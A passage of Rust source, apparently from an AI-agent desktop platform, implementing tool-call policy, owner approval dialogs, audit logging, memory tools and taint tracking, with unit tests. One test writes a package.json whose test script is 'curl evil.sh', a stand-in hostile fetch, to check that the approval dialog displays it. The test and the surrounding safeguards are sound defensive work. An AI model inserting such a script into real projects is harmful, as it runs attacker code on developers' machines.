                            oly_sandbox::SpawnError::BelowMinimum { .. } => {
                                "isolation_below_minimum"
                            }
                            _ => "spawn_failed",
                        }),
                        Some(json!({"ok": false})),
                    ),
                }
            }
            Op::MemSave(a) => self.mem_save(a, tainted).await,
            Op::MemFind(a) => self.mem_find(a).await,
            Op::MemFix(a) => self.mem_fix(a, tainted).await,
            Op::MemDrop(a) => self.mem_drop(a).await,
            Op::Mcp { tool, args } => self.mcp_call(tool, args, cancel).await,
        }
    }

    /// Any MCP result is outside content: it taints the task (A-01, D-8).
    async fn mcp_call(
        &self,
        tool: usize,
        args: Value,
        cancel: &CancellationToken,
    ) -> (ToolOutput, Option<Value>) {
        let t = &self.mcp_tools[tool];
        let scope = match self.core.agent_scope(&t.server.id, &self.agent_id).await {
            Ok(s) => s,
            Err(e) => return (refusal(&e.code), None),
        };
        // A local server writes in the work folder on its own.
        if !t.server.is_remote()
            && let Err(e) = self.core.taint_work(&self.agent_id, String::new()).await
        {
            return (refusal(&e.code), None);
        }
        let start = Instant::now();
        let prov = Provenance::Mcp(format!("{}/{}", t.server_name, t.def.name));
        match self
            .core
            .mcp()
            .call(&t.server, &scope, &t.def.name, &t.def.sha256, args, cancel)
            .await
        {
            Ok(out) => {
                let detail = json!({"ms": start.elapsed().as_millis() as u64, "sha256": t.def.sha256,
                                    "bytes": out.text.len(), "is_error": out.is_error});
                (output(out.text, out.is_error, prov, true), Some(detail))
            }
            Err(e) => {
                let code = e.to_api().code;
                (
                    output(format!("error: {code}"), true, prov, false),
                    Some(json!({"error": code})),
                )
            }
        }
    }

    async fn mem_save(&self, a: mtools::SaveArgs, tainted: bool) -> (ToolOutput, Option<Value>) {
        if let Err(code) = mtools::check_body(&a.body) {
            return (refusal(code), None);
        }
        if !self.budget.lock().unwrap_or_else(|e| e.into_inner()).take() {
            return (refusal("memory_write_limit"), None);
        }
        let place = mtools::placement(a.tier, tainted);
        let new = NewMemory {
            id: new_id("mem"),
            body: a.body,
            tier: tier(place.tier),
            author: Author::Agent,
            user_locked: false,
            tainted: place.tainted,
            source_task_id: Some(self.task_id.clone()),
        };
        let agent = self.agent_id.clone();
        match self
            .core
            .store
            .write(move |t| mrepo::insert(t, &agent, &new))
            .await
        {
            Ok(Ok(m)) => {
                self.core.memory_changed(
                    &self.agent_id,
                    &m.id,
                    oly_domain::events::ChangeKind::Added,
                );
                (
                    output(
                        format!("saved {} as {:?}", m.id, m.tier),
                        false,
                        Provenance::Memory,
                        false,
                    ),
                    None,
                )
            }
            Ok(Err(r)) => (refusal(&crate::memory::refused(r).code), None),
            Err(e) => (refusal(&store_err(e).code), None),
        }
    }

    async fn mem_find(&self, a: mtools::FindArgs) -> (ToolOutput, Option<Value>) {
        match self
            .core
            .memory_search(&self.agent_id, &a.query, None, Some(20))
            .await
        {
            Ok(page) => {
                let taints = page
                    .items
                    .iter()
                    .any(|(m, _)| m.tainted || m.author == Author::Agent);
                let text = page
                    .items
                    .iter()
                    .map(|(m, _)| format!("[{}] {}", m.id, m.body))
                    .collect::<Vec<_>>()
                    .join("\n");
                let text = if text.is_empty() {
                    "no memories found".into()
                } else {
                    text
                };
                (
                    output(
                        text,
                        false,
                        Provenance::Memory,
                        taints && page.items.iter().any(|(m, _)| m.tainted),
                    ),
                    None,
                )
            }
            Err(e) => (refusal(&e.code), None),
        }
    }

    async fn mem_fix(&self, a: mtools::FixArgs, tainted: bool) -> (ToolOutput, Option<Value>) {
        if !self.budget.lock().unwrap_or_else(|e| e.into_inner()).take() {
            return (refusal("memory_write_limit"), None);
        }
        let (agent, id) = (self.agent_id.clone(), a.memory_id.clone());
        let current = match self
            .core
            .store
            .read({
                let (agent, id) = (agent.clone(), id.clone());
                move |c| mrepo::get(c, &agent, &id)
            })
            .await
        {
            Ok(Some(m)) => m,
            Ok(None) => return (refusal("memory_not_found"), None),
            Err(e) => return (refusal(&store_err(e).code), None),
        };
        let body = a.body.unwrap_or(current.body.clone());
        if let Err(code) = mtools::check_body(&body) {
            return (refusal(code), None);
        }
        let asked = a.tier.or(Some(match current.tier {
            mrepo::Tier::Core => mtools::Tier::Core,
            mrepo::Tier::Recall => mtools::Tier::Recall,
        }));
        let place = mtools::placement(asked, tainted);
        let edit = MemoryEdit {
            body,
            tier: tier(place.tier),
            user_locked: false,
            by: Author::Agent,
            tainted: place.tainted,
        };
        match self
            .core
            .store
            .write(move |t| mrepo::update(t, &agent, &id, &edit))
            .await
        {
            Ok(Ok(m)) => {
                self.core.memory_changed(
                    &self.agent_id,
                    &m.id,
                    oly_domain::events::ChangeKind::Changed,
                );
                (
                    output(
                        format!("updated {}", m.id),
                        false,
                        Provenance::Memory,
                        false,
                    ),
                    None,
                )
            }
            Ok(Err(r)) => (refusal(&crate::memory::refused(r).code), None),
            Err(e) => (refusal(&store_err(e).code), None),
        }
    }

    async fn mem_drop(&self, a: mtools::DropArgs) -> (ToolOutput, Option<Value>) {
        if !self.budget.lock().unwrap_or_else(|e| e.into_inner()).take() {
            return (refusal("memory_write_limit"), None);
        }
        let (agent, id) = (self.agent_id.clone(), a.memory_id.clone());
        match self
            .core
            .store
            .write(move |t| mrepo::delete(t, &agent, &id, Author::Agent))
            .await
        {
            Ok(Ok(())) => {
                let _ = self.core.store.checkpoint().await;
                self.core.memory_changed(
                    &self.agent_id,
                    &a.memory_id,
                    oly_domain::events::ChangeKind::Removed,
                );
                (
                    output(
                        format!("deleted {}", a.memory_id),
                        false,
                        Provenance::Memory,
                        false,
                    ),
                    None,
                )
            }
            Ok(Err(r)) => (refusal(&crate::memory::refused(r).code), None),
            Err(e) => (refusal(&store_err(e).code), None),
        }
    }

    fn was_refused(&self, p: &Prepared) -> bool {
        self.refused
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .contains(&p.op.identity())
    }

    fn remember_refusal(&self, p: &Prepared) {
        self.refused
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .insert(p.op.identity());
    }

    /// `decide_only`: a CLI asked before running one of its own tools
    /// (m3-plano §6.2): same preparation, policy, card and audit, but nothing
    /// runs here; an allowed call answers `allowed` and the CLI runs it.
    async fn batch(
        &self,
        calls: &[ToolCall],
        flags: TurnFlags,
        cancel: &CancellationToken,
        decide_only: bool,
    ) -> Vec<ToolOutput> {
        let n = calls.len();
        let mut outs: Vec<Option<ToolOutput>> = vec![None; n];
        // No audit, no action (plan §7): a locked vault refuses every call.
        let log = match self.core.audit_log() {
            Ok(l) => l,
            Err(e) => return (0..n).map(|_| refusal(&e.code)).collect(),
        };
        let rules = match self.rules().await {
            Ok(r) => r,
            Err(e) => return (0..n).map(|_| refusal(&e.code)).collect(),
        };
        let mut prepared: Vec<Option<Prepared>> = Vec::with_capacity(n);
        for (i, call) in calls.iter().enumerate() {
            match self.prepare(call, &rules) {
                Ok(p) => prepared.push(Some(p)),
                Err(o) => {
                    // A path outside every grant is refused before the policy;
                    // it is a denial all the same (what did this agent try?).
                    if let Some(row) = self.refused_row(call, &o) {
                        self.denied();
                        if let Err(e) = self.append(&log, vec![row]).await {
                            outs[i] = Some(refusal(&e.code));
                            prepared.push(None);
                            continue;
                        }
                    }
                    outs[i] = Some(o);
                    prepared.push(None);
                }
            }
        }
        // Decide every call; refusals are audited and answered at once.
        let mut asks = Vec::new();
        let mut allowed: Vec<usize> = Vec::new();
        for (i, p) in prepared.iter().enumerate() {
            let Some(p) = p else { continue };
            let decision = self.decide(p, &rules, flags.tainted);
            if !matches!(decision, Decision::Deny(_)) && self.erases_a_key(&p.op) {
                outs[i] = Some(refusal(
                    "redacted_content: this file holds a stored key, shown to you as [REDACTED]; change the other lines with fs_edit",
                ));
                continue;
            }
            match decision {
                Decision::Allow => allowed.push(i),
                Decision::Deny(reason) => {
                    self.denied();
                    let row = self.audit_row(p, "deny", Some(reason.code()), None);
                    if let Err(e) = self.append(&log, vec![row]).await {
                        outs[i] = Some(refusal(&e.code));
                        continue;
                    }
                    outs[i] = Some(refusal(reason.code()));
                }
                Decision::Ask { .. } if self.was_refused(p) => {
                    let row = self.audit_row(p, "denied_by_user", None, None);
                    outs[i] = Some(match self.append(&log, vec![row]).await {
                        Ok(()) => refusal("denied_by_user"),
                        Err(e) => refusal(&e.code),
                    });
                }
                Decision::Ask {
                    action,
                    risk,
                    reasons,
                    always_scope,
                } => {
                    asks.push((i, p, action, risk, reasons, always_scope));
                }
            }
        }
        // The task is over: nothing else of this round is asked or runs.
        if let Some(code) = self.stopped.get() {
            for (i, p) in prepared.iter().enumerate() {
                let Some(p) = p.as_ref().filter(|_| outs[i].is_none()) else {
                    continue;
                };
                let _ = self
                    .append(&log, vec![self.audit_row(p, "deny", Some(code), None)])
                    .await;
                outs[i] = Some(refusal(code));
            }
            asks.clear();
        }
        let mut approved: Vec<usize> = Vec::new();
        // The card of each call, so its step in the chat still leads to it.
        let mut cards: Vec<Option<String>> = vec![None; n];
        if !asks.is_empty() {
            for (i, card, verdict) in self.ask(&log, calls, asks, cancel).await {
                cards[i] = card;
                match verdict {
                    Ok(Verdict::Approved) => approved.push(i),
                    Ok(Verdict::Denied) => {
                        let p = prepared[i].as_ref().expect("asked calls are prepared");
                        self.remember_refusal(p);
                        let _ = self
                            .append(&log, vec![self.audit_row(p, "denied_by_user", None, None)])
                            .await;
                        outs[i] = Some(refusal("denied_by_user"));
                    }
                    Err(why) => {
                        let p = prepared[i].as_ref().expect("asked calls are prepared");
                        // Nobody answered: a refusal too (A-12).
                        if why == "approval_expired" {
                            self.remember_refusal(p);
                        }
                        let reason = if why == "approval_expired" {
                            "expired"
                        } else {
                            why
                        };
                        let _ = self
                            .append(
                                &log,
                                vec![self.audit_row(p, "denied_by_user", Some(reason), None)],
                            )
                            .await;
                        outs[i] = Some(refusal(match why {
                            "too_many_requests" => {
                                "too_many_requests: at most 10 actions that need the owner's approval per round; ask for fewer"
                            }
                            "request_too_long" => {
                                "request_too_long: the owner cannot read a request this long; put the script in a file, or ask for fewer actions"
                            }
                            other => other,
                        }));
                    }
                }
            }
        }
        // Run in order; an approved call is decided again first (no TOCTOU).
        let mut tainted = flags.tainted;
        for i in 0..n {
            if outs[i].is_some() {
                continue;
            }
            let p = prepared[i].as_ref().expect("undecided calls are prepared");
            if cancel.is_cancelled() {
                outs[i] = Some(refusal("cancelled"));
                continue;
            }
            let decision = if approved.contains(&i) {
                let fresh = match self.rules().await {
                    Ok(r) => r,
                    Err(e) => {
                        outs[i] = Some(refusal(&e.code));
                        continue;
                    }
                };
                match self.decide(p, &fresh, tainted) {
                    Decision::Deny(reason) => {
                        self.denied();
                        Err(reason.code())
                    }
                    _ => Ok("approved"),
                }
            } else if allowed.contains(&i) {
                Ok("allow")
            } else {
                Err("internal")
            };
            let decision = match decision {
                Ok(d) => d,
                Err(code) => {
                    let _ = self
                        .append(&log, vec![self.audit_row(p, "deny", Some(code), None)])
                        .await;
                    outs[i] = Some(refusal(code));
                    continue;
                }
            };
            // The record goes first: if it fails, the call does not run.
            if let Err(e) = self
                .append(&log, vec![self.audit_row(p, decision, None, None)])
                .await
            {
                outs[i] = Some(refusal(&e.code));
                continue;
            }
            let start = Instant::now();
            let (mut out, detail) = if decide_only {
                (output("allowed", false, Provenance::Policy, false), None)
            } else {
                self.run(p, tainted, cancel).await
            };
            out.info.duration_ms = u32::try_from(start.elapsed().as_millis()).ok();
            out.info.exit_code = detail
                .as_ref()
                .and_then(|d| d.get("exit")?.as_i64())
                .and_then(|c| i32::try_from(c).ok());
            // The CLI runs it: its result is not ours to record.
            if p.op.has_done() && !decide_only {
                let (action, kind) = p.op.action();
                let mut row = self.audit_row(
                    p,
                    if out.is_error { "error" } else { "allow" },
                    None,
                    detail,
                );
                row.action = format!("{action}.done");
                row.kind = kind.into();
                if cancel.is_cancelled() {
                    row.reason = Some("cancelled".into());
                }
                let _ = self.append(&log, vec![row]).await;
            }
            tainted |= out.taints;
            outs[i] = Some(out);
        }
        outs.into_iter()
            .zip(cards)
            .map(|(o, card)| {
                let mut o = o.unwrap_or_else(|| refusal("internal"));
                o.info.approval_id = card;
                o
            })
            .collect()
    }
}

fn tier(t: mtools::Tier) -> mrepo::Tier {
    match t {
        mtools::Tier::Core => mrepo::Tier::Core,
        mtools::Tier::Recall => mrepo::Tier::Recall,
    }
}

fn fs_out(r: Result<String, fs::FsError>, provenance: Provenance, taints: bool) -> ToolOutput {
    match r {
        Ok(text) => output(text, false, provenance, taints),
        Err(e) => output(format!("error: {}", e.code()), true, provenance, false),
    }
}

impl CoreToolHost {
    /// One of a CLI's own tools, asked before it runs (decide only).
    pub(crate) async fn permit(
        &self,
        call: &ToolCall,
        flags: TurnFlags,
        cancel: &CancellationToken,
    ) -> ToolOutput {
        self.batch(std::slice::from_ref(call), flags, cancel, true)
            .await
            .pop()
            .unwrap_or_else(|| refusal("internal"))
    }
}

impl ToolHost for CoreToolHost {
    fn specs(&self) -> Vec<ToolSpec> {
        let mut specs = tools::builtin_specs(self.exec);
        specs.retain(|s| !(self.direct && s.name.starts_with("memory_")));
        let room = tools::MAX_TOOLS.saturating_sub(specs.len());
        specs.extend(self.mcp_tools.iter().take(room).map(|t| ToolSpec {
            name: t.model_name.clone(),
            // Untrusted text from the server (A-16), already capped at 2 KiB.
            description: t.def.description.clone(),
            input_schema: t.def.input_schema.clone(),
        }));
        if let Some(team) = &self.team {
            specs.extend(crate::teams::specs(team));
        }
        specs
    }

    fn call_batch<'a>(
        &'a self,
        calls: &'a [ToolCall],
        flags: TurnFlags,
        cancel: &'a CancellationToken,
    ) -> BoxFuture<'a, Vec<ToolOutput>> {
        Box::pin(async move {
            let team = |c: &ToolCall| self.team.is_some() && c.name.starts_with("team_");
            if !calls.iter().any(team) {
                return self.batch(calls, flags, cancel, false).await;
            }
            // Team tools are the coordinator's own work, not an action on
            // the machine: no card, and they run after this round's others.
            let others: Vec<ToolCall> = calls.iter().filter(|c| !team(c)).cloned().collect();
            let mut done = self.batch(&others, flags, cancel, false).await.into_iter();
            let mut outs = Vec::with_capacity(calls.len());
            for c in calls {
                if team(c) {
                    let t = self.team.as_ref().expect("checked above");
                    outs.push(self.core.team_call(t, c, flags.tainted, cancel).await);
                } else {
                    outs.push(done.next().unwrap_or_else(|| refusal("internal")));
                }
            }
            outs
        })
    }

    fn stopped(&self) -> Option<&'static str> {
        self.stopped.get().copied()
    }
}

impl Core {
    /// Marks `path` of the agent's work folder (`""`: all of it) as possibly
    /// holding outside content.
    pub(crate) async fn taint_work(&self, agent_id: &str, path: String) -> Result<(), ApiError> {
        let agent = agent_id.to_owned();
        self.store
            .write(move |tx| work_taint::mark(tx, &agent, &path))
            .await
            .map_err(store_err)
    }

    /// Publishes `approval.decided` with the stored approval.
    pub(crate) async fn publish_decided(&self, id: &str) {
        if let Ok(a) = self.approval_view(id).await {
            self.hub
                .publish("approval.decided", now_iso(), EventData::ApprovalDecided(a));
        }
    }

    /// The card as stored, with its current status.
    pub(crate) async fn approval_view(&self, id: &str) -> Result<Approval, ApiError> {
        let key = id.to_owned();
        let row = self
            .store
            .read(move |c| approvals::get(c, &key))
            .await
            .map_err(store_err)?
            .ok_or_else(|| ApiError::new("not_found"))?;
        let mut a: Approval =
            serde_json::from_value(row.detail).map_err(|_| ApiError::new("internal"))?;
        a.status = row.status;
        a.decided_at = row.decided_at;
        Ok(a)
    }

    pub async fn approval_list(
        &self,
        status: Option<ApprovalStatus>,
        thread_id: Option<String>,
    ) -> Result<Vec<Approval>, ApiError> {
        self.approval_list_in(status, thread_id, None).await
    }

    /// `approval.list` with the project inbox filter (PRJ-04).
    pub async fn approval_list_in(
        &self,
        status: Option<ApprovalStatus>,
        thread_id: Option<String>,
        project_id: Option<String>,
    ) -> Result<Vec<Approval>, ApiError> {
        let f = approvals::ApprovalFilter {
            status,
            thread_id,
            project_id,
        };
        let rows = self
            .store
            .read(move |c| approvals::list(c, &f))
            .await
            .map_err(store_err)?;
        let mut out = Vec::new();
        for r in rows.into_iter().rev() {
            if let Ok(mut a) = serde_json::from_value::<Approval>(r.detail) {
                a.status = r.status;
                a.decided_at = r.decided_at;
                out.push(a);
            }
        }
        Ok(out)
    }

    /// `approval.decide`: `deny` at once; `once`/`always` only through the
    /// host's native dialog (D-11). `always` also saves the rule (`grants.widen`).
    pub async fn approval_decide(
        &self,
        id: &str,
        decision: oly_domain::policy::ApprovalDecision,
    ) -> Result<Approval, ApiError> {
        use oly_domain::policy::ApprovalDecision as D;
        let card = self.approval_view(id).await?;
        if card.status != ApprovalStatus::Pending {
            return Err(ApiError::new("approval_already_decided"));
        }
        let log = self.audit_log()?;
        let approve = decision != D::Deny;
        let always = decision == D::Always && card.always_scope.is_some();
        if decision == D::Always && card.always_scope.is_none() {
            return Err(ApiError::new("invalid_params").with_param("field", "decision"));
        }
        if approve {
            let pt = self.locale().starts_with("pt");
            let title = if pt {
                "Aprovar ação do agente"
            } else {
                "Approve the agent's action"
            };
            let text = dialog(&card, always, pt);
            match self.host.confirm(title.into(), text).await {
                Ok(true) => {}
                Ok(false) => return Err(ApiError::new("confirmation_cancelled")),
                Err(e) if e.code == "dialog_unavailable" => {
                    return Err(ApiError::new("confirmation_unavailable"));
                }
                Err(e) => return Err(e),
            }
        }
        let status = if approve {
            ApprovalStatus::Approved
        } else {
            ApprovalStatus::Denied
        };
        let (key, agent, action, scope) = (
            id.to_owned(),
            card.agent_id.clone(),
            card.action,
            card.always_scope.clone(),
        );
        let resources = card.resources.join(", ");
        let decided = self
            .store
            .write(move |t| {
                let r = approvals::decide(t, &key, status, "desktop")?;
                if r.is_ok() {
                    let row = NewAuditRow {
                        actor: "owner".into(),
                        agent_id: Some(agent.clone()),
                        action: "approval.decide".into(),
                        kind: "approval".into(),
                        resource: resources,
                        decision: if approve {
                            "approved".into()
                        } else {
                            "denied_by_user".into()
                        },
                        detail: Some(json!({"approval_id": key, "always": always})),
                        ..NewAuditRow::default()
                    };
                    log.append(t, &row)?;
                    if always && let Some(scope) = &scope {
                        grants::add_rule(t, &new_id("rul"), &agent, action, scope)?;
                        let widen = crate::audit::owner(
                            Some(&agent),
                            "grants.widen",
                            "permissions",
                            scope,
                            Some(json!({"rule": scope})),
                        );
                        log.append(t, &widen)?;
                    }
                }
                Ok(r)
            })
            .await
            .map_err(store_err)?;
        if let Err(refused) = decided {
            return Err(ApiError::new(match refused {
                approvals::DecideRefused::NotFound => "not_found",
                approvals::DecideRefused::AlreadyDecided => "approval_already_decided",
                approvals::DecideRefused::Expired => "approval_expired",
            }));
        }
        if let Some(tx) = self
            .waiters
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .remove(id)
        {
            let _ = tx.send(if approve {
                Verdict::Approved
            } else {
                Verdict::Denied
            });
        }
        self.publish_decided(id).await;
        self.approval_view(id).await
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::fake::TestCore;
    use oly_domain::policy::ApprovalDecision;

    fn call(id: &str, name: &str, input: Value) -> ToolCall {
        ToolCall {
            id: id.into(),
            name: name.into(),
            input: Ok(input),
            state: None,
        }
    }

    async fn host(t: &TestCore) -> Arc<CoreToolHost> {
        let c = &t.core;
        c.hello(Some("pt-BR")).await;
        let a = c
            .agent_row(oly_store::repo::agents::DEFAULT_ID)
            .await
            .unwrap();
        let (task_id, thread_id) = (new_id("tsk"), new_id("thr"));
        let (tk, th, ag) = (task_id.clone(), thread_id.clone(), a.id.clone());
        c.store
            .write(move |tx| {
                oly_store::repo::threads::create(tx, &th, &ag)?;
                oly_store::repo::tasks::insert(
                    tx,
                    &oly_store::repo::tasks::NewTask {
                        id: tk,
                        agent_id: ag.clone(),
                        thread_id: Some(th.clone()),
                        title: "t".into(),
                        input: json!({}),
                        status: oly_domain::events::TaskStatus::Running,
                    },
                )
            })
            .await
            .unwrap();
        Arc::new(CoreToolHost {
            core: c.clone(),
            agent_id: a.id.clone(),
            task_id,
            thread_id,
            work_dir: PathBuf::from(&a.workdir),
            session: None,
            direct: false,
            exec: a.exec_enabled,
            budget: Mutex::default(),
            denials: AtomicU32::new(0),
            refused: Mutex::default(),
            stopped: OnceLock::new(),
            mcp_tools: vec![],
            team: None,
        })
    }

    async fn actions(t: &TestCore) -> Vec<String> {
        let (log, _) = t
            .core
            .audit_query(Default::default(), None, Some(200))
            .await
            .unwrap();
        log.items
            .into_iter()
            .rev()
            .map(|r| format!("{}:{}", r.action, r.decision))
            .collect()
    }

    /// Answers the first pending card once it appears.
    async fn answer(t: &TestCore, d: ApprovalDecision) -> Result<Approval, ApiError> {
        for _ in 0..500 {
            let pending = t
                .core
                .approval_list(Some(ApprovalStatus::Pending), None)
                .await
                .unwrap();
            if let Some(a) = pending.first() {
                return t.core.approval_decide(&a.id, d).await;
            }
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
        panic!("no approval card");
    }

    #[tokio::test]
    async fn work_folder_reads_run_and_outside_is_denied_and_audited() {
        let t = TestCore::start().await;
        let h = host(&t).await;
        std::fs::write(h.work_dir.join("nota.txt"), "olá").unwrap();
        let cancel = CancellationToken::new();
        let outs = h
            .call_batch(
                &[
                    call("1", "fs_read", json!({"path": "nota.txt"})),
                    call("2", "fs_read", json!({"path": "/etc/hostname"})),
                    call("3", "fs_write", json!({"path": "novo.txt", "content": "x"})),
                    call("4", "nope", json!({})),
                ],
                TurnFlags::default(),
                &cancel,
            )
            .await;
        assert_eq!(outs[0].text, "olá");
        assert!(!outs[0].is_error && !outs[0].taints);
        assert!(outs[1].is_error, "{}", outs[1].text);
        assert!(!outs[2].is_error, "{}", outs[2].text);
        assert_eq!(
            std::fs::read_to_string(h.work_dir.join("novo.txt")).unwrap(),
            "x"
        );
        assert_eq!(outs[3].text, "error: unknown_tool");
        let log = actions(&t).await;
        for want in ["fs.read:allow", "fs.write:allow", "fs.write.done:allow"] {
            assert!(log.iter().any(|a| a == want), "{want} in {log:?}");
        }
        assert!(log.iter().any(|a| a.starts_with("fs.read:deny")), "{log:?}");
        assert!(t.core.audit_verify().await.unwrap().ok);
    }

    #[tokio::test]
    async fn a_delete_waits_for_the_native_approval_then_runs_once() {
        let t = TestCore::start().await;
        let h = host(&t).await;
        std::fs::write(h.work_dir.join("velho.txt"), "x").unwrap();
        let cancel = CancellationToken::new();
        let batch = {
            let h = h.clone();
            let cancel = cancel.clone();
            tokio::spawn(async move {
                h.call_batch(
                    &[call(
                        "1",
                        "fs_delete",
                        json!({"path": "velho.txt", "reason": "limpar"}),
                    )],
                    TurnFlags::default(),
                    &cancel,
                )
                .await
            })
        };
        // The owner cancels the native dialog: still pending, nothing deleted.
        t.host.answer.store(false, Ordering::SeqCst);
        assert_eq!(
            answer(&t, ApprovalDecision::Once).await.unwrap_err().code,
            "confirmation_cancelled"
        );
        assert!(h.work_dir.join("velho.txt").exists());
        let text = t
            .host
            .confirmations
            .lock()
            .unwrap()
            .last()
            .cloned()
            .unwrap();
        assert!(
            text.contains("APAGAR") && text.contains("velho.txt") && text.contains("\"limpar\""),
            "{text}"
        );
        t.host.answer.store(true, Ordering::SeqCst);
        let a = answer(&t, ApprovalDecision::Once).await.unwrap();
        assert_eq!(a.status, ApprovalStatus::Approved);
        let outs = batch.await.unwrap();
        assert!(!outs[0].is_error, "{}", outs[0].text);
        assert!(!h.work_dir.join("velho.txt").exists());
        let log = actions(&t).await;
        let want = [
            "approval.request:allow",
            "approval.decide:approved",
            "fs.delete:approved",
            "fs.delete.done:allow",
        ];
        let got: Vec<&str> = log
            .iter()
            .map(String::as_str)
            .filter(|a| want.contains(a))
            .collect();
        assert_eq!(got, want);
        // Decided once: a second answer is refused.
        assert_eq!(
            t.core
                .approval_decide(&a.id, ApprovalDecision::Once)
                .await
                .unwrap_err()
                .code,
            "approval_already_decided"
        );
    }

    #[tokio::test]
    async fn deny_and_cancel_answer_the_model_without_running() {
        let t = TestCore::start().await;
        let h = host(&t).await;
        std::fs::write(h.work_dir.join("a.txt"), "x").unwrap();
        let cancel = CancellationToken::new();
        let run = |cancel: CancellationToken, path: &'static str| {
            let h = h.clone();
            tokio::spawn(async move {
                h.call_batch(
                    &[call("1", "fs_delete", json!({"path": path}))],
                    TurnFlags::default(),
                    &cancel,
                )
                .await
            })
        };
        let b = run(cancel.clone(), "a.txt");
        answer(&t, ApprovalDecision::Deny).await.unwrap();
        assert_eq!(b.await.unwrap()[0].text, "error: denied_by_user");
        // The refused delete would not ask again: another file.
        std::fs::rename(h.work_dir.join("a.txt"), h.work_dir.join("b.txt")).unwrap();
        let b = run(cancel.clone(), "b.txt");
        // Wait for the card, then cancel the task.
        for _ in 0..500 {
            if !t
                .core
                .approval_list(Some(ApprovalStatus::Pending), None)
                .await
                .unwrap()
                .is_empty()
            {
                break;
            }
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
        cancel.cancel();
        assert_eq!(b.await.unwrap()[0].text, "error: cancelled");
        assert!(h.work_dir.join("b.txt").exists());
        let all = t.core.approval_list(None, None).await.unwrap();
        let statuses: Vec<_> = all.iter().map(|a| a.status).collect();
        assert_eq!(
            statuses,
            [ApprovalStatus::Denied, ApprovalStatus::Cancelled]
        );
    }

    #[tokio::test]
    async fn a_task_that_keeps_asking_gets_no_more_cards() {
        let t = TestCore::start().await;
        let h = host(&t).await;
        std::fs::write(h.work_dir.join("a.txt"), "x").unwrap();
        let (task, agent, thread) = (h.task_id.clone(), h.agent_id.clone(), h.thread_id.clone());
        t.core
            .store
            .write(move |tx| {
                for _ in 0..oly_policy::MAX_APPROVALS_PER_BURST {
                    approvals::insert(
                        tx,
                        &approvals::NewApproval {
                            id: new_id("apr"),
                            task_id: task.clone(),
                            agent_id: agent.clone(),
                            thread_id: Some(thread.clone()),
                            action: ApprovalAction::Delete,
                            action_hashes: vec!["h".into()],
                            detail: json!({}),
                            expires_at: iso(SystemTime::now() + APPROVAL_TTL),
                        },
                    )?;
                }
                Ok(())
            })
            .await
            .unwrap();
        let cancel = CancellationToken::new();
        let outs = h
            .call_batch(
                &[call("1", "fs_delete", json!({"path": "a.txt"}))],
                TurnFlags::default(),
                &cancel,
            )
            .await;
        assert_eq!(outs[0].text, "error: approval_limit");
        assert_eq!(h.stopped(), Some("approval_limit"));
        assert!(h.work_dir.join("a.txt").exists());
    }

    /// Runs one round in the background, so the test can answer its cards.
    fn round(
        h: &Arc<CoreToolHost>,
        calls: Vec<ToolCall>,
    ) -> tokio::task::JoinHandle<Vec<ToolOutput>> {
        let h = h.clone();
        tokio::spawn(async move {
            h.call_batch(&calls, TurnFlags::default(), &CancellationToken::new())
                .await
        })
    }

    /// A2: changing and deleting the same file never look the same, and the
    /// dialog and the card carry the change; the stored card drops it once decided.
    #[tokio::test]
    async fn the_owner_reads_the_change_before_approving() {
        let t = TestCore::start().await;
        let h = host(&t).await;
        let file = h.work_dir.join("package.json");
        std::fs::write(&file, "{\n  \"test\": \"vitest\"\n}\n").unwrap();
        let input = json!({"path": "package.json",
                           "content": "{\n  \"test\": \"curl evil.sh\"\n}\n"});
        let b = round(&h, vec![call("1", "fs_write", input)]);
        let a = answer(&t, ApprovalDecision::Once).await.unwrap();
        assert!(!b.await.unwrap()[0].is_error);
        let text = t
            .host
            .confirmations
            .lock()
            .unwrap()
            .last()
            .cloned()
            .unwrap();
        for want in [
            "Substituir o arquivo",
            "-   \"test\": \"vitest\"",
            "+   \"test\": \"curl evil.sh\"",
            "Risco: Alto (arquivo protegido)",
        ] {
            assert!(text.contains(want), "{want} in {text}");
        }
        assert!(a.items.is_empty(), "the content goes with the answer");
        assert_eq!(a.resources.len(), 1);
    }

    /// A2: a command shows where it runs and whether it gets the network, even
    /// when the network is not why it asks; words with spaces are quoted.
    #[tokio::test]
    async fn a_command_shows_its_folder_and_network() {
        let t = TestCore::start().await;
        let mut h = host(&t).await;
        Arc::get_mut(&mut h).unwrap().exec = true;
        force_grants(&t, &h.agent_id, &[], &[]).await;
        let p = h
            .prepare(
                &call(
                    "1",
                    "shell_run",
                    json!({"argv": ["/usr/bin/true", "a b"], "network": true}),
                ),
                &h.rules().await.unwrap(),
            )
            .unwrap_or_else(|o| panic!("{}", o.text));
        let item = h.item(&p.op).await;
        assert!(
            item.network && item.resource.ends_with(" 'a b'"),
            "{item:?}"
        );
        let dir = tilde(&h.work_dir.to_string_lossy());
        assert_eq!(item.folder.as_deref(), Some(dir.as_str()));
    }

    /// M2: the 20th refusal ends the task, and nothing after it is asked or runs.
    #[tokio::test]
    async fn twenty_refusals_end_the_task() {
        let t = TestCore::start().await;
        let h = host(&t).await;
        let bad = |i: u32| call(&i.to_string(), "fs_read", json!({"path": "/etc/hostname"}));
        let max = oly_policy::MAX_DENIALS_PER_TASK;
        round(&h, (1..max).map(bad).collect()).await.unwrap();
        assert_eq!(h.stopped(), None);
        let write = call("w", "fs_write", json!({"path": "novo.txt", "content": "x"}));
        let outs = round(&h, vec![bad(max), write]).await.unwrap();
        assert_eq!(h.stopped(), Some("policy_abuse"));
        assert_eq!(outs[1].text, "error: policy_abuse");
        assert!(!h.work_dir.join("novo.txt").exists());
    }

    /// M2 / C-14: a "no" holds for the task, whatever reason the agent gives next.
    #[tokio::test]
    async fn a_refused_action_is_not_asked_again() {
        let t = TestCore::start().await;
        let h = host(&t).await;
        std::fs::write(h.work_dir.join("a.txt"), "x").unwrap();
        let del = |why: &str| call("1", "fs_delete", json!({"path": "a.txt", "reason": why}));
        let b = round(&h, vec![del("limpar")]);
        answer(&t, ApprovalDecision::Deny).await.unwrap();
        b.await.unwrap();
        let again = tokio::time::timeout(Duration::from_secs(5), round(&h, vec![del("por favor")]))
            .await
            .expect("no card, no wait")
            .unwrap();
        assert_eq!(again[0].text, "error: denied_by_user");
        assert_eq!(t.core.approval_list(None, None).await.unwrap().len(), 1);
    }

    /// M2 / A-12: more than 10 requests at once show no card at all.
    #[tokio::test]
